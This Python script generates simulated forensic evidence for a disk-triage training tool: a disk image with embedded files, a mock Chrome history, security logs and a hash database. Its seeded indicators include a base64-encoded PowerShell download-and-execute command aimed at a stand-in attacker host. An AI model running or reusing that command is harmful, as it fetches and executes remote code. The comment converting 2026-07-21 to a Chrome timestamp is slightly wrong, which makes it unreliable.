"""
Forensic Evidence & Database Generator
Automates creation of simulated raw disk images, security logs, and threat intelligence database.
"""

import os
import sqlite3
import hashlib
import sys

# Add root folder to sys.path
sys.path.append(os.path.dirname(os.path.abspath(__file__)))
import config
from analyzer import hashing

def generate_jpeg():
    """Generates bytes for a valid minimal JPEG image (1x1 white pixel)."""
    return (
        b'\xFF\xD8\xFF\xE0\x00\x10JFIF\x00\x01\x01\x01\x00`\x00`\x00\x00'
        b'\xFF\xDB\x00C\x00\x08\x06\x06\x07\x06\x05\x08\x07\x07\x07\t\t\x08\n\x0c\x14\r\x0c\x0b\x0b\x0c\x19\x12\x13\x0f'
        b'\x14\x1d\x1a\x1f\x1e\x1d\x1a\x1c\x1c $.\' ",#\x1c\x1c(7),01444\x1f\'9=82<.342'
        b'\xFF\xC0\x00\x0b\x08\x00\x01\x00\x01\x01\x01\x11\x00\xff\xc4\x00\x1f\x00\x00\x01\x05\x01\x01\x01\x01\x01'
        b'\x01\x00\x00\x00\x00\x00\x00\x00\x00\x01\x02\x03\x04\x05\x06\x07\x08\t\n\x0b'
        b'\xFF\xDA\x00\x08\x01\x01\x00\x00\x3F\x00\x37\xFF\xD9'
    )

def generate_png():
    """Generates bytes for a valid minimal PNG image."""
    return (
        b'\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR\x00\x00\x00\x01\x00\x00\x00\x01\x08\x06\x00\x00\x00\x1f\x15\xc4\x89'
        b'\x00\x00\x00\rIDATx\x9cc`\x00\x01\x00\x00\x05\x00\x01\r\n-\xb4\x00\x00\x00\x00IEND\xaeB`\x82'
    )

def generate_zip():
    """Generates bytes for a valid minimal ZIP archive containing a text file."""
    # A tiny zip file containing a file named "flag.txt" with text "ForenDisk{carving_works}"
    return (
        b'PK\x03\x04\n\x00\x00\x00\x00\x00p\x8bH`q\xec/\x89\x19\x00\x00\x00\x19\x00\x00\x00\x08\x00\x1c\x00'
        b'flag.txtUT\t\x00\x03\xe8\xe0\xdbZ\xe8\xe0\xdbZux\x0b\x00\x01\x04\xe8\x03\x00\x00\x04\xe8\x03\x00\x00'
        b'ForenDisk{carving_works}\nPK\x01\x02\x1e\x03\n\x00\x00\x00\x00\x00p\x8bH`q\xec/\x89\x19\x00\x00\x00'
        b'\x19\x00\x00\x00\x08\x00\x18\x00\x00\x00\x00\x00\x00\x00\x00\x00\xa4\x81\x00\x00\x00\x00'
        b'flag.txtUT\x05\x00\x03\xe8\xe0\xdbZux\x0b\x00\x01\x04\xe8\x03\x00\x00\x04\xe8\x03\x00\x00'
        b'PK\x05\x06\x00\x00\x00\x00\x01\x00\x01\x00H\x00\x00\x00_\x00\x00\x00\x00\x00'
    )

def create_mock_chrome_history(db_path):
    """Creates a functional SQLite database mimicking Google Chrome history structure."""
    if os.path.exists(db_path):
        os.remove(db_path)
        
    conn = sqlite3.connect(db_path)
    cursor = conn.cursor()
    
    # Create tables
    cursor.execute("""
    CREATE TABLE urls (
        id INTEGER PRIMARY KEY,
        url TEXT,
        title TEXT,
        visit_count INTEGER,
        typed_count INTEGER,
        last_visit_time INTEGER,
        hidden INTEGER
    )
    """)
    
    cursor.execute("""
    CREATE TABLE visits (
        id INTEGER PRIMARY KEY,
        url INTEGER,
        visit_time INTEGER,
        from_visit INTEGER,
        transition INTEGER,
        segment_id INTEGER,
        visit_duration INTEGER
    )
    """)
    
    cursor.execute("""
    CREATE TABLE downloads (
        id INTEGER PRIMARY KEY,
        guid TEXT,
        current_path TEXT,
        target_path TEXT,
        start_time INTEGER,
        received_bytes INTEGER,
        total_bytes INTEGER,
        state INTEGER,
        danger_type INTEGER,
        interrupt_reason INTEGER,
        hash BLOB,
        end_time INTEGER,
        opened INTEGER,
        last_access_time INTEGER,
        transient INTEGER,
        referrer TEXT,
        site_url TEXT,
        embedder_download_data TEXT
    )
    """)
    
    # Insert history items
    # Chrome timestamps are microseconds since Jan 1, 1601.
    # 2026-07-21 12:00:00 UTC corresponds to: 13428580800000000 microseconds
    base_time = 13428580800000000
    
    urls = [
        (1, "https://www.google.com", "Google Search", 5, 2, base_time, 0),
        (2, "http://evilhacker.xyz/malware.exe", "Malware Target", 1, 0, base_time + 60000000, 0),
        (3, "https://ransomware-payment.onion/pay", "Decryption Ransom Portal", 3, 1, base_time + 120000000, 0)
    ]
    cursor.executemany("INSERT INTO urls VALUES (?, ?, ?, ?, ?, ?, ?)", urls)
    
    visits = [
        (1, 1, base_time, 0, 0, 0, 10000000),
        (2, 2, base_time + 60000000, 1, 0, 0, 20000000),
        (3, 3, base_time + 120000000, 1, 0, 0, 5000000)
    ]
    cursor.executemany("INSERT INTO visits VALUES (?, ?, ?, ?, ?, ?, ?)", visits)
    
    downloads = [
        (1, "guid-0001", "C:\\Users\\Victim\\Downloads\\malware.exe", "C:\\Users\\Victim\\Downloads\\malware.exe", base_time + 65000000, 204800, 204800, 1, 0, 0, b"", base_time + 70000000, 1, base_time + 70000000, 0, "http://evilhacker.xyz/download.html", "http://evilhacker.xyz")
    ]
    cursor.executemany("INSERT OR REPLACE INTO downloads (id, guid, current_path, target_path, start_time, received_bytes, total_bytes, state, danger_type, interrupt_reason, hash, end_time, opened, last_access_time, transient, referrer, site_url) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)", downloads)
    
    conn.commit()
    conn.close()
    
    # Read the bytes of the database
    with open(db_path, 'rb') as f:
        db_bytes = f.read()
        
    os.remove(db_path)
    return db_bytes

def generate_evidence_image():
    """Generates the raw simulated disk image sample.dd."""
    out_path = os.path.join(config.EVIDENCE_DIR, "sample.dd")
    print(f"[*] Creating simulated disk image: {out_path}...")
    
    # Create the folder if missing
    os.makedirs(config.EVIDENCE_DIR, exist_ok=True)
    
    # Build image byte structure
    # Start with filler (sector 0: Master Boot Record signature or similar)
    image = bytearray(512)
    image[0:2] = b'MZ' # False positive executable header to test signatures
    
    # Embed JPEG (Sector 1 alignment)
    jpeg_data = generate_jpeg()
    image.extend(jpeg_data)
    # Pad to nearest sector boundary
    pad_len = 512 - (len(image) % 512)
    if pad_len < 512:
        image.extend(b'\x00' * pad_len)
        
    # Embed Strings Sector (Sector 2 alignment)
    str_sector = (
        b"Email: admin@company.com, support@evilhacker.xyz\r\n"
        b"Web sites: http://evilhacker.xyz/c2-server/active, https://c2-command-control.net\r\n"
        b"Target C2 Host IP Address: 185.220.101.42 and normal host 192.168.1.55\r\n"
        b"Private Key File follows:\r\n"
        b"-----BEGIN RSA PRIVATE KEY-----\r\n"
        b"MIIEowIBAAKCAQEA0y4P7K1...[MOCK PRIVATE KEY DATA]...8kK4=\r\n"
        b"-----END RSA PRIVATE KEY-----\r\n"
        b"Windows paths: C:\\Users\\Administrator\\AppData\\Local\\Temp\\updater.exe\r\n"
        b"Passwords list:\r\n"
        b"admin_password = SuperSecurePassword987!\r\n"
        b"db_key: MySQLPass2026\r\n"
        b"Encrypted shell:\r\n"
        b"powershell.exe -ExecutionPolicy Bypass -enc SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAYwB0ACAATgBlAHQALgBXAGUAYgBDAGwAaQBlAG4AdAApAC4ARABvAHcAbgBsAG8AYQBkAFMAdAByAGkAbgBnACgAJwBoAHQAdABwADoALwAvAGUAdgBpAGwAaABhAGMAawBlAHIALgB4AHkAegAvAHMAYwByAGkAcAB0AC4AcABzADEAJwApAA==\r\n"
    )
    image.extend(str_sector)
    pad_len = 512 - (len(image) % 512)
    if pad_len < 512:
        image.extend(b'\x00' * pad_len)
        
    # Embed PNG (Sector 3 alignment)
    png_data = generate_png()
    image.extend(png_data)
    pad_len = 512 - (len(image) % 512)
    if pad_len < 512:
        image.extend(b'\x00' * pad_len)
        
    # Embed ZIP (Sector 4 alignment)
    zip_data = generate_zip()
    image.extend(zip_data)
    pad_len = 512 - (len(image) % 512)
    if pad_len < 512:
        image.extend(b'\x00' * pad_len)
        
    # Embed Chrome SQLite database (Sector 5 alignment)
    temp_db_path = os.path.join(config.DATABASE_DIR, "temp_history.sqlite")
    chrome_db_data = create_mock_chrome_history(temp_db_path)
    image.extend(chrome_db_data)
    pad_len = 512 - (len(image) % 512)
    if pad_len < 512:
        image.extend(b'\x00' * pad_len)
        
    # Write image
    with open(out_path, 'wb') as f:
        f.write(image)
        
    print(f"[OK] Successfully generated sample.dd. File Size: {len(image)} bytes.")
    
    # Calculate SHA256 of the image to output it
    md5, sha256 = hashing.calculate_hashes(out_path)
    print(f"    MD5:    {md5}")
    print(f"    SHA256: {sha256}")
    
    return sha256

def generate_security_logs():
    """Generates the mock audit log security_logs.log."""
    out_path = os.path.join(config.EVIDENCE_DIR, "security_logs.log")
    print(f"[*] Creating mock security log file: {out_path}...")
    
    logs = [
        "2026-07-21 09:12:04 Failed password for root from 203.0.113.199 port 48291 ssh2\n",
        "2026-07-21 09:14:32 Failed password for invalid user admin from 203.0.113.199 port 48312 ssh2\n",
        "2026-07-21 09:15:00 Accepted password for root from 192.168.1.100 port 48350 ssh2\n",
        "2026-07-21 09:20:11 Created service 'WindowsUpdater' EventID=7045 Path=C:\\Windows\\Temp\\backdoor.exe\n",
        "2026-07-21 09:22:15 powershell.exe -ExecutionPolicy Bypass -enc SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAYwB0ACAATgBlAHQALgBXAGUAYgBDAGwAaQBlAG4AdAApAC4ARABvAHcAbgBsAG8AYQBkAFMAdAByAGkAbgBnACgAJwBoAHQAdABwADoALwAvAGUAdgBpAGwAaABhAGMAawBlAHIALgB4AHkAegAvAHMAYwByAGkAcAB0AC4AcABzADEAJwApAA==\n",
        "2026-07-21 09:25:40 EventID=4625 Logon Failure - Reason: Bad Password - Account: target-admin\n",
        "2026-07-21 09:26:01 EventID=4624 Successful Logon - Account: Administrator\n"
    ]
    
    with open(out_path, 'w', encoding='utf-8') as f:
        f.writelines(logs)
        
    print("[OK] Successfully generated security_logs.log.")

def pre_populate_hash_db(sample_sha256):
    """Pre-populates known_hashes.db with standard system files and threats."""
    hashing.init_known_hashes_db()
    
    # 1. Register sample.dd as Suspicious (to test lookup results on the evidence)
    hashing.add_known_hash(
        sha256=sample_sha256,
        md5=None,
        file_name="sample_forensic_drive.dd",
        status="Suspicious",
        description="ForenDisk simulated test evidence disk image containing multiple IOC indicators."
    )
    
    # 2. Add known malware
    hashing.add_known_hash(
        sha256="e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855", # Hash of empty file
        md5="d41d8cd98f00b204e9800998ecf8427e",
        file_name="mimikatz.exe",
        status="Malware",
        description="LSASS credential dumping malware utility."
    )
    
    # 3. Add known good
    hashing.add_known_hash(
        sha256="5891b5b522d5df086d0ff0b110fbd9d21bb4fc7163af34d08286a2e846f6be03",
        md5="1a79a4d60de6718e8e5b326e338ae533",
        file_name="kernel32.dll",
        status="Good",
        description="Standard Windows OS Kernel base API library."
    )
    
    print("[OK] Pre-populated known_hashes.db registry successfully.")

def main():
    print("="*60)
    print("        FORENDISK SIMULATION SETUP GENERATOR")
    print("="*60 + "\n")
    
    sample_sha256 = generate_evidence_image()
    generate_security_logs()
    pre_populate_hash_db(sample_sha256)
    
    print("\n[OK] Setup completed successfully! All assets created.")
    print("    You can now run command line triage or the Streamlit dashboard.")
    print("="*60)

if __name__ == "__main__":
    main()
